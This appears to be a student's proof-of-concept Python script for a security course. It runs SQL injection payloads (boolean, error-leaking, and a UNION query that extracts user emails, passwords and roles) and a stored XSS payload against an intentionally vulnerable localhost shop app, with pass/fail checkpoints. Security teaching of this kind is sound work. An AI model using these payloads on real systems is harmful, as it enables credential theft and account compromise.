#!/usr/bin/env python3
"""
PoC — A05 Injection on EShop (SUT): SQL Injection + Stored XSS.

Owner: Trần Thanh An (23120017) — A05 Injection + A10.
Scope: localhost only. EShop is an intentionally vulnerable SUT provided by the
course. Do not run against any system you do not own or are not authorised to test.

Design (maps to the three course-required parts):
  - Record & Playback : each case replays a fixed request against the API.
  - Data-driven       : all cases live in the CASES list; add a row, not code.
  - Checkpoints       : every case has a `check` that asserts PASS/FAIL, so the
                        script returns a non-zero exit code if any PoC fails.

Vulnerabilities exercised (STT in docs/khao-sat/EShop_Danh_sach_loi_gop_nhom.md):
  #23  SQL Injection  — GET /api/products?search=  (server.js:144, string concat)
  #59  SQL error leak — same sink returns err.message in a 500 HTML body (server.js:149)
  #25  Stored self-XSS — POST /api/register name is stored verbatim and echoed back
                        unescaped; frontend-web/src/App.jsx:27 renders the *logged-in
                        user's own* name with dangerouslySetInnerHTML, so it fires in
                        the attacker's own session (self-XSS). The genuine cross-victim
                        stored XSS is #26 (shipping_address on the admin orders page,
                        frontend-admin/src/App.jsx:801) — see poc_fix_comparison.md.
  (#15 password disclosure is observed in passing: the login response echoes the
   stored password; it is Hương/Ngọc's area, only noted here.)

Usage:
  python scripts/poc_injection.py                 # default http://localhost:3000
  python scripts/poc_injection.py --url http://localhost:3000
  python scripts/poc_injection.py --out admin/weekly/W05/23120017/poc_output.txt

Only stdlib is used (urllib) so no pip install is needed.
"""
import argparse
import json
import sys
import time
import urllib.parse
import urllib.request

# ---------------------------------------------------------------------------
# Small HTTP helpers (stdlib only)
# ---------------------------------------------------------------------------


def http_get(base, path, params):
    url = base + path + "?" + urllib.parse.urlencode(params)
    req = urllib.request.Request(url, method="GET")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:  # 500 etc. still carry a body we want
        return e.code, e.read().decode("utf-8", "replace")


def http_post_json(base, path, obj):
    data = json.dumps(obj).encode("utf-8")
    req = urllib.request.Request(
        base + path, data=data, method="POST",
        headers={"Content-Type": "application/json"},
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


# ---------------------------------------------------------------------------
# Checkpoints: each returns (passed: bool, note: str)
# ---------------------------------------------------------------------------


def chk_baseline(status, body):
    rows = json.loads(body)
    return (len(rows) == 1, f"'iPhone' returns {len(rows)} row (expected 1)")


# Number of products with no search filter, measured at startup so the boolean
# checkpoint is not tied to a hardcoded seed size.
FULL_PRODUCT_COUNT = None


def chk_boolean(status, body):
    rows = json.loads(body)
    # Boolean-true injection must return the WHOLE products table, i.e. as many
    # rows as the unfiltered /api/products, and more than the single 'iPhone' match.
    expected = FULL_PRODUCT_COUNT
    ok = len(rows) > 1 and (expected is None or len(rows) == expected)
    return (ok, f"returned {len(rows)} rows (full table = {expected} => injection dumped all products)")


def chk_error_leak(status, body):
    leaked = status == 500 and "SQLITE_ERROR" in body
    return (leaked, f"HTTP {status}; raw SQLite error in body = {leaked}")


def chk_union_creds(status, body):
    rows = json.loads(body)
    creds = [r["name"] for r in rows if r.get("description") == "pwned"]
    got_admin = any("Admin123!" in c for c in creds)
    return (got_admin, f"exfiltrated {len(creds)} credential rows; admin password present = {got_admin}")


def chk_stored_xss(status, body):
    # body is the login response; the stored name must come back byte-for-byte,
    # i.e. NOT HTML-escaped. If it were escaped we'd see &lt;img ...
    user = json.loads(body).get("user", {})
    name = user.get("name", "")
    raw = "<img" in name and "&lt;" not in name
    return (raw, f"stored name returned unescaped = {raw}; value={name!r}")


# ---------------------------------------------------------------------------
# Data-driven case table
# ---------------------------------------------------------------------------

XSS_PAYLOAD = "<img src=x onerror=alert(document.cookie)>"

CASES = [
    {
        "id": "SQLi-0", "stt": "-", "kind": "baseline",
        "desc": "Baseline: normal keyword search",
        "method": "GET", "path": "/api/products", "params": {"search": "iPhone"},
        "check": chk_baseline,
    },
    {
        "id": "SQLi-1", "stt": "#23", "kind": "sqli",
        "desc": "Boolean injection ' OR '1'='1  -> dumps whole products table",
        "method": "GET", "path": "/api/products", "params": {"search": "' OR '1'='1"},
        "check": chk_boolean,
    },
    {
        "id": "SQLi-2", "stt": "#23/#59", "kind": "sqli",
        "desc": "Broken-syntax injection ' -> leaks raw SQLite error (info disclosure)",
        "method": "GET", "path": "/api/products", "params": {"search": "'"},
        "check": chk_error_leak,
    },
    {
        "id": "SQLi-3", "stt": "#23", "kind": "sqli",
        "desc": "UNION injection -> exfiltrate email|password|role from users table",
        "method": "GET", "path": "/api/products",
        "params": {"search": "zzz' UNION SELECT id, email || '|' || password || '|' || role, 0, 'pwned', '', 0 FROM users -- "},
        "check": chk_union_creds,
    },
    # XSS is a two-step case: register (store) then login (observe round-trip).
    {
        "id": "XSS-1", "stt": "#25", "kind": "xss",
        "desc": "Stored self-XSS: register name = <img onerror=...>; server echoes it unescaped (fires in own session)",
        "method": "XSS_REGISTER_LOGIN", "path": "/api/register",
        "params": {"name": XSS_PAYLOAD},
        "check": chk_stored_xss,
    },
]


def run_case(base, case, log):
    log(f"\n[{case['id']}] {case['stt']}  {case['desc']}")
    if case["method"] == "GET":
        status, body = http_get(base, case["path"], case["params"])
        log(f"    GET {case['path']}?search={case['params']['search']!r}")
    elif case["method"] == "XSS_REGISTER_LOGIN":
        email = f"xss_{int(time.time()*1000)}@poc.test"
        reg = {"name": case["params"]["name"], "email": email, "password": "x"}
        rs, rb = http_post_json(base, "/api/register", reg)
        log(f"    POST /api/register name={case['params']['name']!r} -> HTTP {rs}")
        status, body = http_post_json(base, "/api/login", {"email": email, "password": "x"})
        log(f"    POST /api/login -> HTTP {status}")
    else:
        return False

    passed, note = case["check"](status, body)
    snippet = body if len(body) <= 220 else body[:220] + "..."
    log(f"    response: {snippet}")
    log(f"    CHECKPOINT: {'PASS' if passed else 'FAIL'} — {note}")
    return passed


def main():
    ap = argparse.ArgumentParser(description="EShop A05 Injection PoC (SQLi + stored XSS)")
    ap.add_argument("--url", default="http://localhost:3000", help="backend base URL")
    ap.add_argument("--out", default=None, help="also write the run log to this file")
    args = ap.parse_args()

    # EShop seed data contains Vietnamese text; force UTF-8 so printing product
    # names does not crash on a Windows cp1252 console.
    try:
        sys.stdout.reconfigure(encoding="utf-8")
    except Exception:  # noqa: BLE001 - older Python / non-reconfigurable stream
        pass

    buf = []

    def log(msg=""):
        print(msg)
        buf.append(msg)

    log("=" * 72)
    log("EShop A05 Injection PoC — SQLi + Stored XSS")
    log(f"Target: {args.url}   Time: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    log("Author: Tran Thanh An (23120017). Localhost / authorised test only.")
    log("Note: the XSS case registers a new user each run, so the users table grows")
    log("      and the UNION row count rises between runs (checkpoints are robust to it).")
    log("=" * 72)

    # Measure the unfiltered product count so chk_boolean is seed-size-independent.
    global FULL_PRODUCT_COUNT
    try:
        _, full = http_get(args.url, "/api/products", {})
        FULL_PRODUCT_COUNT = len(json.loads(full))
    except Exception:  # noqa: BLE001 - leave as None; chk_boolean then only needs >1
        FULL_PRODUCT_COUNT = None

    results = []
    for case in CASES:
        try:
            results.append((case["id"], run_case(args.url, case, log)))
        except Exception as e:  # noqa: BLE001 - PoC: surface any error as a failed checkpoint
            log(f"    CHECKPOINT: FAIL — exception: {e}")
            results.append((case["id"], False))

    log("\n" + "-" * 72)
    passed = sum(1 for _, ok in results if ok)
    for cid, ok in results:
        log(f"  {cid:8} {'PASS' if ok else 'FAIL'}")
    log(f"\nTotal: {passed}/{len(results)} checkpoints passed")
    log("-" * 72)

    if args.out:
        with open(args.out, "w", encoding="utf-8") as f:
            f.write("\n".join(buf) + "\n")
        print(f"\n[written] {args.out}")

    # Non-zero exit if any checkpoint failed, so CI / graders see the signal.
    sys.exit(0 if passed == len(results) else 1)


if __name__ == "__main__":
    main()
